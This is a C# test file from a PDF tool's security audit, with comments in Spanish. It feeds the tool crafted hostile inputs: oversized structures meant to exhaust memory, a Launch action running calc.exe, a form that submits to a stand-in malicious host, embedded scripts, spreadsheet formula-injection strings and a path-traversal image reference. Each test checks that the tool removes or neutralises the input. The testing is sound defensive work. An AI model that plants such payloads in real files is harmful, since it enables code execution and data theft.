using System.Reflection;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using CalioPdf.Core.Conversion;
using CalioPdf.Core.Creation;
using CalioPdf.Core.Documents;
using CalioPdf.Core.Editing;
using CalioPdf.Core.Fonts;
using CalioPdf.Core.Forms;
using CalioPdf.Core.Ocr;
using CalioPdf.Core.Overlay;
using CalioPdf.Core.Rendering;
using CalioPdf.Core.Signing;
using CalioPdf.Core.Tools;
using KillerPdf.Engine.Authoring;
using KillerPdf.Engine.Security;
using KillerPdf.Engine.Writing;

namespace CalioPdf.Tools;

/// <summary>Cuelgues, memoria y descuidos con los datos, de la auditoría de la 1.4.0.</summary>
internal static partial class SafetyTest
{
    private static string? Light(int seconds, int megas, Action what)
    {
        long before = GC.GetTotalAllocatedBytes();
        return Ends(seconds, what) ?? Yes(GC.GetTotalAllocatedBytes() - before < megas * 1_000_000L, $"pide {(GC.GetTotalAllocatedBytes() - before) / 1_000_000} MB");
    }

    private static object? Hidden(Type type, string method, params object?[] with) => type.GetMethod(method, BindingFlags.NonPublic | BindingFlags.Static)!.Invoke(null, with);
    private static string Many(int count, string what) => string.Concat(Enumerable.Repeat(what, count));

    private static IEnumerable<(string, Func<string?>)> Fifth()
    {
        // ───────────────────────── Cuelgues y memoria ─────────────────────────
        yield return ("anotación-repetida-miles-de-veces", () =>
        {
            byte[] pdf = Page(Say("Hola"), page: $"/Annots[{Many(20_000, "6 0 R ")}]", more: $"<</Type/Annot/Subtype/Text/Rect[50 50 70 70]/Contents({new string('a', 90_000)})>>");
            int found = 0;
            return Light(8, 400, () => found = OverlayService.Read(TextEditService.OpenDocument(pdf)).Count) ?? Yes(found == 1, $"salen {found}");
        });
        yield return ("anotaciones-distintas-salen-todas", () =>
        {
            byte[] pdf = Page(Say("Hola"), page: $"/Annots[{string.Concat(Enumerable.Range(6, 500).Select(i => $"{i} 0 R "))}]", more: [.. Enumerable.Range(0, 500).Select(i => $"<</Type/Annot/Subtype/Text/Rect[50 50 70 70]/Contents(nota {i})>>")]);
            int found = OverlayService.Read(TextEditService.OpenDocument(pdf)).Count;
            return Yes(found == 500, $"salen {found} de 500");
        });
        yield return ("capas-repetidas-al-pasar-a-pdfa", () =>
        {
            byte[] pdf = Page(Say("Hola"), root: $"/OCProperties<</OCGs[{Many(20_000, "6 0 R ")}]/D<</Order[]>>/Configs[{Many(20_000, "7 0 R ")}]>>", more: ["<</Type/OCG/Name(Capa)>>", "<</Name(Una)/Order[]>>"]);
            return Light(15, 1500, () => Archived(pdf));
        });
        yield return ("certificado-con-una-lista-de-anulados-mal-hecha", () =>
        {
            using var key = ECDsa.Create();
            var asked = new CertificateRequest("CN=Prueba", key, HashAlgorithmName.SHA256);
            // DistributionPoint con un nombre que es un OID normal, no una dirección.
            asked.CertificateExtensions.Add(new X509Extension("2.5.29.31", [0x30, 0x0B, 0x30, 0x09, 0xA0, 0x07, 0xA0, 0x05, 0x06, 0x03, 0x2A, 0x03, 0x04], false));
            using X509Certificate2 made = asked.CreateSelfSigned(DateTimeOffset.Now, DateTimeOffset.Now.AddDays(2));
            return Ends(5, () => ((IEnumerable<Uri>)Hidden(typeof(ValidationData), "Places", made)!).ToList());
        });
        yield return ("subrayado-ondulado-lejísimos", () => Light(8, 500, () =>
            Hidden(typeof(OverlayService), "DrawSquiggle", new PdfContentStreamBuilder(), 6e21, 6e21 + 2e6, 0.0, 700.0, 3000)));
        yield return ("miles-de-palabras-una-encima-de-otra", () =>
        {
            // Letra enorme en cada línea y todas las palabras dentro de su recuadro.
            var all = new StringBuilder("BT /F1 4 Tf 50 200 Td\n");
            for (int i = 0; i < 12_000; i++) all.Append($"1 0 0 1 {50 + i % 97 * 3} {150 + i % 89} Tm (a{i % 977}) Tj\n");
            for (int i = 0; i < 300; i++) all.Append($"/F1 300 Tf 1 0 0 1 {10 + i % 7} {20 + i} Tm (WWW) Tj\n");
            byte[] pdf = Page(all.Append("ET").ToString());
            return Ends(18, () => TextEditService.GetBlocks(TextEditService.OpenDocument(pdf), 0));
        });
        yield return ("un-programa-de-letra-con-mil-nombres", () =>
        {
            string font = Directory.EnumerateFiles("/usr/share/fonts", "*.ttf", SearchOption.AllDirectories).OrderBy(f => new FileInfo(f).Length).First(f => new FileInfo(f).Length > 100_000);
            byte[] data = File.ReadAllBytes(font);
            const int names = 1000;
            byte[] pdf = Page(Say("Hola"), resources: "/Otras<<" + string.Concat(Enumerable.Range(0, names).Select(i => $"/D{i} {7 + i} 0 R")) + ">>", more:
                [Stream(Encoding.Latin1.GetString(data), $"/Length1 {data.Length}"), .. Enumerable.Range(0, names).Select(i => $"<</Type/FontDescriptor/FontName/Letra{i}/Flags 32/FontFile2 6 0 R>>")]);
            var fonts = new EmbeddedFonts(TextEditService.OpenDocument(pdf));
            if (fonts.All.Count < names) return $"solo salen {fonts.All.Count} letras";
            return Light(15, data.Length / 1_000_000 * 5 + 300, () => { foreach (EmbeddedFont f in fonts.All) fonts.LoadProgram(f.Name); });
        });
        yield return ("casilla-con-una-letra-de-un-millón-de-cifras", () =>
        {
            string long_ = $"<</Type/Annot/Subtype/Widget/FT/Tx/Rect[50 200 150 220]/F 4/DA({new string('1', 60_000)})/T(c";
            byte[] pdf = Page(Say("Hola"), page: $"/Annots[{string.Concat(Enumerable.Range(6, 40).Select(i => $"{i} 0 R "))}]", root: $"/AcroForm<</Fields[{string.Concat(Enumerable.Range(6, 40).Select(i => $"{i} 0 R "))}]>>", more: [.. Enumerable.Range(0, 40).Select(i => long_ + i + ")>>")]);
            return Ends(8, () => FormService.Read(pdf));
        });
        yield return ("número-larguísimo-en-una-casilla", () => Ends(2, () => FormService.ParseNumber(new string('1', 500_000) + "x")));
        yield return ("letra-con-miles-de-nombres-enormes", () =>
        {
            // Una tabla de nombres con 4.000 entradas que apuntan todas al mismo trozo de 60 KB.
            byte[] name = new byte[6 + 12 * 4000 + 60_000];
            void Two(int at, int what) { name[at] = (byte)(what >> 8); name[at + 1] = (byte)what; }
            Two(2, 4000); Two(4, 6 + 12 * 4000);
            for (int i = 0; i < 4000; i++) { int at = 6 + 12 * i; Two(at, 3); Two(at + 2, 1); Two(at + 4, 0x409); Two(at + 6, 1); Two(at + 8, 60_000); Two(at + 10, 0); }
            byte[] file = new byte[28 + name.Length];
            file[1] = 1; file[5] = 1;
            "name"u8.CopyTo(file.AsSpan(12));
            file[23] = 28;
            for (int i = 0; i < 4; i++) file[24 + i] = (byte)(name.Length >> (24 - 8 * i));
            name.CopyTo(file, 28);
            return Light(4, 60, () => { try { SfntInfo.Read(file); } catch (Exception e) when (e is IndexOutOfRangeException or ArgumentException) { } });
        });

        // ───────────────────────── Quitar y tachar ─────────────────────────
        yield return ("acción-que-se-hace-pasar-por-etiqueta", () =>
        {
            byte[] pdf = Page(Say("Hola"), page: "/Annots[6 0 R 7 0 R]", more:
                ["<</Type/Annot/Subtype/Link/Rect[0 0 90 90]/A<</S/Launch/F(calc.exe)/K 0>>>>", "<</Type/Annot/Subtype/Link/Rect[0 0 90 90]/A<</S/SubmitForm/F(http://malo.example/)/Pg 3 0 R>>>>"]);
            return No(Inside(Tool("limpiar", pdf).Document!), "calc.exe", "malo.example");
        });
        yield return ("código-de-un-objeto-en-3d", () => No(Inside(Tool("limpiar", Page(Say("Hola"), page: "/Annots[6 0 R]", more:
            ["<</Type/Annot/Subtype/3D/Rect[0 0 90 90]/3DD 7 0 R>>", Stream("datos", "/Type/3D/Subtype/U3D/OnInstantiate 8 0 R"), Stream("app.alert('SECRETO')")])).Document!), "SECRETO"));
        yield return ("código-de-un-formulario-xfa-escrito-de-otra-forma", () =>
        {
            string xml = "<t:template xmlns:t='http://www.xfa.org/schema/xfa-template/3.0/'><t:script>app.alert(1)</t:script></t:template>";
            foreach (string data in new[] { xml, "\u00FE\u00FF" + Encoding.Latin1.GetString(Encoding.BigEndianUnicode.GetBytes(xml)), "\u00FF\u00FE" + Encoding.Latin1.GetString(Encoding.Unicode.GetBytes(xml)) })
                if (!HiddenData.HasFormScript(Page(Say("Hola"), root: "/AcroForm<</Fields[]/XFA 6 0 R>>", more: Stream(data)))) return $"no ve el código de «{data[..12]}»";
            return Yes(!HiddenData.HasFormScript(Page(Say("Hola"), root: "/AcroForm<</Fields[]/XFA 6 0 R>>", more: Stream("<template><description/></template>"))), "ve código donde no lo hay");
        });
        yield return ("tachar-dni-y-teléfonos-escritos-de-otra-forma", () =>
        {
            string[] ids = ["12.345.678-Z", "12 345 678 Z", "X-1.234.567-L", "B-12.345.674", "B12345674"], phones = ["+44 20 7946 0958", "0049 30 901820", "+34 612 345 678", "612 34 56 78"];
            string text = string.Concat(ids.Concat(phones).Select((t, i) => Say(t, 50, 370 - 20 * i)));
            string left = Text(Tool("tachar-datos", Page(text + Say("Pedido 2026-0012345", 50, 40)), ("dni", "sí"), ("teléfono", "sí")).Document!);
            return No(left.Replace(" ", ""), [.. ids.Concat(phones).Select(t => t.Replace(" ", ""))]) ?? Yes(left.Contains("2026"), "tacha también un número de pedido");
        });
        yield return ("tachar-un-texto-partido-en-dos-renglones", () =>
        {
            byte[] pdf = Page(Say("Contrato firmado por Juan") + Say("Garrido en Burgos", 50, 284));
            foreach (string whole in new[] { "sí", "no" })
                if (Text(Tool("tachar-datos", pdf, ("texto", "Juan Garrido"), ("palabras", whole)).Document!).Contains("Garrido")) return $"con palabras completas «{whole}», queda «Garrido»";
            return null;
        });
        yield return ("tachar-también-la-copia-del-programa-que-lo-hizo", () =>
        {
            byte[] pdf = Page("/Span<</ActualText(Juan Garrido)>>BDC " + Say("Juan Garrido") + " EMC " + Say("Lo demás", 50, 100), page: "/Thumb 6 0 R/PieceInfo<</Prog<</Private 7 0 R>>>>", root: "/PieceInfo<</Prog<</Private 8 0 R>>>>",
                more: [Stream(Many(4, "MINIATURA-CON-DATOS"), "/Width 5/Height 5/BitsPerComponent 8/ColorSpace/DeviceRGB"), Stream("texto original de Juan Garrido"), Stream("otra copia de Juan Garrido")]);
            byte[] made = Tool("tachar-datos", pdf, ("texto", "Juan Garrido")).Document!;
            return No(Inside(made), "Garrido", "MINIATURA-CON-DATOS") ?? Yes(Text(made).Contains("Lo dem"), "se lleva lo de al lado");
        });
        yield return ("tachar-avisa-de-las-imágenes", () =>
        {
            byte[] pdf = Page(Say("Juan Garrido") + string.Concat(Enumerable.Range(0, 5).Select(i => Say("Una línea normal con bastantes letras", 50, 280 - 8 * i))) + "q 300 0 0 200 50 50 cm /I1 Do Q", resources: "/XObject<</I1 6 0 R>>", more: Photo);
            string said = Tool("tachar-datos", pdf, ("texto", "Juan Garrido")).Message;
            return Yes(said.Contains("imágenes"), $"dice «{said}»");
        });
        yield return ("texto-invisible-en-un-grupo-que-también-se-ve", () =>
        {
            byte[] pdf = Page("BT 3 Tr ET /G1 Do BT 0 Tr ET q 1 0 0 1 0 -100 cm /G1 Do Q", resources: "/XObject<</G1 6 0 R>>", more: Stream(Say("VISTO"), "/Type/XObject/Subtype/Form/BBox[0 0 400 400]/Resources<</Font<</F1 5 0 R>>>>"));
            var (made, _, unread) = HiddenText.Remove(pdf, [0]);
            return Yes(Text(made).Contains("VISTO"), "borra lo que se ve") ?? Yes(unread.Count == 1, "no dice que ahí puede quedar");
        });
        yield return ("quitar-contraseña-pide-la-de-permisos", () =>
        {
            // Deja imprimir, modificar y copiar, que es lo que se miraba, pero no en buena calidad ni comentar.
            byte[] limited = PdfDocumentEncryptionWriter.EncryptWithPasswords(TextEditService.OpenDocument(Page(Say("Hola"))), new PdfPasswordEncryptionOptions
            {
                UserPassword = "abre", OwnerPassword = "manda", Algorithm = PdfPasswordEncryptionAlgorithm.Aes256Cbc, AllowLowQualityPrinting = true, AllowHighQualityPrinting = false,
                AllowContentCopying = true, AllowDocumentModification = true, AllowDocumentAssembly = true, AllowAnnotationModification = false, AllowFormFilling = true
            });
            string Said(string key) { try { return Tool("desproteger", limited, ("clave", key)).Message; } catch (ToolError e) { return "no: " + e.Message; } }
            return Yes(Said("abre").StartsWith("no:"), "la quita con la de abrir") ?? Yes(!Said("manda").StartsWith("no:"), "con la de permisos no deja: " + Said("manda"));
        });
        yield return ("analizar-dice-lo-que-no-se-puede-leer", () =>
        {
            string said = string.Join("\n", Tool("analizar", Page(Say("Hola"), page: "/Raro 6 0 R", more: "<</Roto [1 2 (sin cerrar>>")).Report.Select(r => r.ToString()));
            return Yes(said.Contains("mal escrita"), $"dice «{said}»");
        });

        // ───────────────────────── Lo que sale del programa ─────────────────────────
        yield return ("firma-dibujada-fija-al-sacar-páginas", () =>
        {
            byte[] signed = new OverlayService(Fonts).Add(Page(Say("Hola")), 0, 0, new KillerPdf.Engine.Documents.PdfContentBounds(50, 50, 200, 100), new OverlaySpec { Kind = OverlayKind.Signature, Text = "Juan" });
            using DocumentSession session = DocumentSession.FromBytes(signed);
            if (session.Overlays.Count != 1) return $"la prueba no vale: {session.Overlays.Count} firmas";
            return Yes(OverlayService.Read(TextEditService.OpenDocument(session.BytesToShare())).Count == 0, "sale suelta") ?? Yes(session.Overlays.Count == 1, "ha cambiado el documento abierto");
        });
        yield return ("guardar-conserva-los-permisos-del-fichero", () =>
        {
            if (OperatingSystem.IsWindows()) return null;
            string path = Temp("mio.pdf", Page(Say("Hola")));
            File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite);
            using DocumentSession session = DocumentSession.Open(path);
            session.Save(path);
            return Yes(File.GetUnixFileMode(path) == (UnixFileMode.UserRead | UnixFileMode.UserWrite), $"queda {File.GetUnixFileMode(path)}");
        });
        yield return ("carpetas-de-paso-solo-del-usuario", () => OperatingSystem.IsWindows() ? null : Yes((File.GetUnixFileMode(CalioPdf.Core.Brand.NewTempFolder()) & (UnixFileMode.OtherRead | UnixFileMode.GroupRead)) == 0, "la lee cualquiera"));
        yield return ("fórmula-a-mitad-de-una-celda", () =>
        {
            foreach (string bad in new[] { "Juan,=HYPERLINK(\"http://malo\")", "Uno\n=cmd|'/c calc'!A1", "a;+cmd|x", "a\t@SUM(A1)" })
                if (!SheetWriter.Cell(bad).Contains('\'') || System.Text.RegularExpressions.Regex.IsMatch(SheetWriter.Cell(bad), "[;,\\t\\n]\"*[=+@]")) return $"«{bad}» sale «{SheetWriter.Cell(bad)}»";
            foreach (string good in new[] { "Calle Mayor, 3", "Total; -12,50", "a, b - c", "5,-3" })
                if (SheetWriter.Cell(good).Contains('\'')) return $"«{good}» sale «{SheetWriter.Cell(good)}»";
            return null;
        });
        yield return ("adjuntos-que-ejecuta-cada-sistema", () =>
        {
            foreach (string bad in new[] { "a.command", "a.desktop", "a.AppImage", "a.sh", "a.iqy", "a.webloc", "a.pkg", "a.exe", "a.appref-ms" }) if (!ForeignFile.CanRun(bad)) return $"no avisa de «{bad}»";
            foreach (string good in new[] { "a.pdf", "a.docx", "a.xlsx", "a.jpg", "a.txt", "a.xml" }) if (ForeignFile.CanRun(good)) return $"avisa de «{good}»";
            return null;
        });
        yield return ("imagen-de-otra-carpeta-en-un-texto", () =>
        {
            string top = Directory.CreateTempSubdirectory("seguridad-").FullName, notes = Directory.CreateDirectory(Path.Combine(top, "casa", "libro", "notas")).FullName;
            using var bitmap = new SkiaSharp.SKBitmap(8, 8);
            using SkiaSharp.SKData png = bitmap.Encode(SkiaSharp.SKEncodedImageFormat.Png, 90);
            foreach (string at in new[] { Path.Combine(top, "privada.png"), Path.Combine(notes, "a.png"), Path.Combine(notes, "..", "b.png") }) File.WriteAllBytes(at, png.ToArray());
            int Pictures(string from) => TextReaders.Markdown($"![x]({from})", notes, 400).OfType<Picture>().Count();
            return Yes(Pictures("a.png") == 1 && Pictures("../b.png") == 1, "no pone las suyas") ?? Yes(Pictures("../../../privada.png") == 0 && Pictures(Path.Combine(top, "privada.png")) == 0, "mete una de fuera");
        });
        yield return ("casilla-escondida-no-se-lleva-datos", () =>
        {
            byte[] pdf = Page(Say("Hola"), page: "/Annots[6 0 R 7 0 R 8 0 R]", root: "/AcroForm<</DA(/Helv 10 Tf 0 g)/Fields[6 0 R 7 0 R 8 0 R]>>", more:
                ["<</Type/Annot/Subtype/Widget/FT/Tx/T(Nombre)/DA(/Helv 10 Tf 0 g)/Rect[50 200 150 220]/F 4>>", "<</Type/Annot/Subtype/Widget/FT/Tx/T(IBAN)/DA(/Helv 10 Tf 0 g)/Rect[50 150 51 151]/F 4>>",
                 "<</Type/Annot/Subtype/Widget/FT/Tx/T(Clave)/DA(/Helv 10 Tf 0 g)/Rect[50 100 150 120]/F 36>>"]);
            string data = Temp("datos.csv", Encoding.UTF8.GetBytes("Nombre;IBAN;Clave\nAna;ES9121000418450200051332;4821\n"));
            var fields = FormService.Read(Tool("importar-datos", pdf, ("fichero", data)).Document!).ToDictionary(f => f.Name, f => f.Value);
            return Yes(fields["Nombre"] == "Ana", "no rellena la que se ve") ?? Yes(fields["IBAN"].Length + fields["Clave"].Length == 0, "rellena las que no se ven");
        });
    }
}
